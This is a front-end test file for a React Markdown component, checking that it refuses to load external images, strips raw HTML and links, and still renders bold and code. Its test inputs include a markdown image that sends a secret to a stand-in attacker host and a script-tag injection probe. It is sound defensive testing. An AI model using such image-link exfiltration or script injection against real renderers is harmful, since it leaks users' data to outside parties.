import { render, screen } from '@testing-library/react'
import { describe, expect, it } from 'vitest'

import '../i18n'
import { Markdown } from './Markdown'

describe('Markdown', () => {
  it('never loads external images (exfiltration channel)', () => {
    const { container } = render(
      <Markdown text={'![x](https://evil.example/log?secret=abc)'} />,
    )
    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText(/imagine externă neîncărcată/)).toBeInTheDocument()
    expect(screen.getByText('https://evil.example/log?secret=abc')).toBeInTheDocument()
  })

  it('does not render raw HTML or clickable links', () => {
    const { container } = render(
      <Markdown text={'<script>alert(1)</script>\n\nText <b>bold</b> [aici](https://example.org)'} />,
    )
    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('a')).toBeNull()
    expect(container.querySelector('b')).toBeNull()
    expect(screen.getByText(/\(https:\/\/example\.org\)/)).toBeInTheDocument()
  })

  it('renders basic formatting', () => {
    const { container } = render(<Markdown text={'**bold** and `code`'} />)
    expect(container.querySelector('strong')?.textContent).toBe('bold')
    expect(container.querySelector('code')?.textContent).toBe('code')
  })
})
